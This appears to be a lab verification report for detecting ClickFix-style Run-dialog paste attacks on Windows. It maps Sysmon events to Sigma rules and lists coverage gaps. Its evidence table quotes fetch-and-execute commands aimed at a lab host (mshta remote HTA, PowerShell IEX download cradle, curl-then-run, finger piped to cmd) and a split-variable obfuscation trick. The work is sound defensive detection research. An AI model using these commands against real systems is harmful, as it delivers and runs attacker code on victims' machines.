# Verification scenarios: clickfix-runmru-execution

## Scope

Using `NETWORK.md` as the authoritative topology, the verified victim was
**win10inv** (VM 120, Windows 10 build 19045) at `192.168.1.70` on the target
network `192.168.1.0/24`. The benign payload host and callback sink was
**kali** at `192.168.4.50`, using TCP 8080 for Forms A–C and TCP 79 for Form E.
The `10.9.0.0/24` management network was control-plane context only and was
never an attack destination.

No traffic attributable to the declared attack tools
(mshta/powershell/cmd/curl/finger) left the lab — they contacted only
192.168.4.50 (ports 8080/79); the only off-lab traffic was OS telemetry
(svchost.exe to public DNS resolvers), recorded in the check-lab-scope.py
manifest via EID3 attribution (no NSM in .21).

The 269-event normalized export contains seven declared-tool EID 3 connections
to port 8080 and the Form-E connection to port 79. Port-79 record 44738 has PID
5148 and event time `15:08:35.955Z`, matching the finger process in record
44481, though Sysmon emitted `<unknown process>` in the network event's Image
field. The off-lab svchost attribution comes from the separate post-run safety
manifest, not from this normalized export. No packet, Zeek, Suricata,
HTTP-header, or network User-Agent evidence is claimed.

This iteration verifies five of eight Windows scenarios: 5/8 = 62.5%, meeting
the 0.6 coverage floor. It verifies execution after a modeled ClickFix paste;
it does not detect the lure page, social-engineering text, clipboard operation,
or human interaction itself.

## Run method and provenance

The declared run window was `2026-12-10T15:08:03Z` through
`2026-12-10T15:08:43Z`. The Proxmox guest agent started
`C:\lab\victim-run-iter3.ps1` through PowerShell as `NT AUTHORITY\SYSTEM`.
For each form the script wrote a modeled command to
`HKU\.DEFAULT\...\Explorer\RunMRU`, updated `MRUList`, and launched the
corresponding executable.

Every top process is therefore parented by the guest-agent PowerShell trigger,
not `explorer.exe`. The EID 13 values independently establish the modeled
RunMRU artifact, but this noninteractive execution does not prove that a human
pasted a command or pressed Enter.

## Five forms verified in iteration 3

| Form | RunMRU evidence | Process, file, and network evidence | ATT&CK mapping |
| --- | --- | --- | --- |
| **A — remote HTA** | Record 42803: `mshta http://192.168.4.50:8080/verify.hta\1` | Records 42815/42914/42925 show `mshta -> cmd -> PowerShell`; record 42914 contains `set x=pow`, `set y=ershell`, `call %x%%y%`, and `EncodedCommand`. EID 3 records 43749/43750/43755 reached kali:8080. EID 11 records 42909/43108/43249 show the cached HTA and markers. | T1204.002; T1218.005; T1059.001 |
| **B — PowerShell IEX download cradle** | Record 43779: `powershell ... IEX (New-Object Net.WebClient).DownloadString('http://192.168.4.50:8080/cradle')\1` | Record 43781 is the cradle process. EID 3 records 44050/44051 reached kali:8080; EID 4104 records 851/853 expose the cradle and benign returned stage; EID 11 record 44039 is marker B. | T1204.002; T1059.001 |
| **C — cmd curl downloader** | Record 44080: `cmd /c curl.exe ... -o %TEMP%\c.ps1 & powershell.exe ... -File %TEMP%\c.ps1\1` (Sysmon doubles `%` in Details) | Records 44082/44084/44087 show `cmd -> curl` and `cmd -> PowerShell`. EID 3 records 44408/44409 reached kali:8080. EID 11 records 44085/44264 show `c.ps1` and marker C; EID 4104 record 866 shows the benign script. | T1204.002; T1059.001; T1105 |
| **D — inline mshta vbscript** | Record 44440: `mshta vbscript:Execute(...CreateTextFile...)\1` | Record 44442 is a single mshta process; EID 11 record 44453 attributes marker D to it. No child interpreter or network event was observed for its ProcessGuid. | T1204.002; T1218.005 |
| **E — finger-protocol downloader** | Record 44471: `finger lab@192.168.4.50 \| cmd\1` | Records 44473/44481/44482/44489 show `cmd -> finger` plus the pipe's `cmd -> PowerShell` execution path. EID 3 record 44738 is the PID-correlated TCP connection to `192.168.4.50:79`; `evidence/kali-finger.log` records the request. EID 4104 record 882 and EID 11 record 44668 show the delivered benign marker action. | T1204.002; T1059.001; T1105 |

The benign payload references are `evidence/payloads/verify.hta`,
`evidence/payloads/server.py`, and `evidence/payloads/stage1-decoded.ps1`;
`evidence/SHA256SUMS.txt` is their safety hash manifest. Those three payload
files are absent from this supplied working copy, so their hashes were not
recomputed here.

## Rule coverage and precision

- `registry_set_clickfix_runmru_download.yml` matches all five RunMRU values:
  records 42803, 43779, 44080, 44440, and 44471. The added `finger ` token is
  required for Form E because that value contains neither `cmd /c` nor another
  prior token.
- `proc_creation_mshta_spawns_shell.yml` matches only Form A, record 42914.
  Form D is a measured blind spot because its inline scriptlet stays inside
  mshta and spawns no child. SigmaHQ already ships equivalent mshta child
  coverage; this local medium-level rule is a portable complementary hunt, not
  a novelty claim.
- `proc_creation_runmru_split_var_encoded_powershell.yml` matches only Form A,
  record 42914. Its `set ` + `call %` + `EncodedCommand` conjunction now accepts
  arbitrary variable names. It detects the cmd.exe runtime-assembly layer,
  where the interpreter name is absent and built from environment-variable
  fragments before `-EncodedCommand` is passed.
- `proc_creation_cmd_child_http_download_to_file.yml` matches only Form C,
  record 44084. It does not match Form E: finger uses port 79, has no HTTP(S)
  URL or file-output switch, and pipes commands to cmd rather than writing the
  transfer to a file.

All four rules are experimental and keep `fp_likelihood`, `precision_notes`,
`recommended_role`, and `level` together. The RunMRU rule is a low-FP,
level-high alert; the three supporting rules are level-medium hunts.

## Upstream overlap and distinct contribution

Forms A, B, and C are already covered by SigmaHQ level-high rules for remote
mshta, PowerShell IEX/WebClient download cradles, and cmd/download behavior.
Those upstream rules should be adopted and measured. This verification's
distinct contributions are:

1. the RunMRU registry artifact, which supplies cross-form paste provenance;
2. the runtime-assembly rule, which sees the split-variable cmd.exe layer.

SigmaHQ's `proc_creation_win_powershell_encode.yml` fires on the child
PowerShell `-EncodedCommand`, not on the cmd.exe command where the obfuscation
lives. The local split-variable rule therefore covers a genuinely uncovered
defense-evasion layer. The local mshta-child rule, by contrast, is explicitly
an equivalent portable complement to existing SigmaHQ coverage.

## Open scenario gaps

These three Windows scenarios are **OPEN** and lab-runnable. They are not
LAB-CAPABILITY exclusions:

- **Genuine interactive Run-dialog paste — OPEN, highest priority.** Not yet
  verified. win10inv currently has no interactive desktop session, and this
  run used the guest agent as SYSTEM. Consequently every top process is
  guest-agent-parented and RunMRU lands in `HKU\.DEFAULT`, not
  `HKU\<SID>\...`. Verification requires an interactive console paste that
  yields `explorer.exe` parentage and a user-SID RunMRU value.
- **WebDAV/UNC map from the Run dialog — OPEN.** No WebDAV service or UNC share
  was stood up in this run; this was a skipped step, not a missing lab
  capability. The current RunMRU rule also has no UNC `\\` token.
- **FileFix / Explorer address-bar paste — OPEN.** FileFix produces no RunMRU
  artifact, so the primary rule is structurally blind. It needs the alternative
  `explorer.exe`-parent provenance signal. SigmaHQ ships FileFix rules that the
  lab can later grade.

macOS ClickFix and Linux ClickFix remain **LAB-CAPABILITY** exclusions: there
is no macOS host and no `linux_verify_baseline`. See
[lab-capabilities.md](../../../../playbooks/lab-capabilities.md). The lack of
NSM is also a documented sensor limitation, but it is not used to relabel the
three runnable Windows gaps.
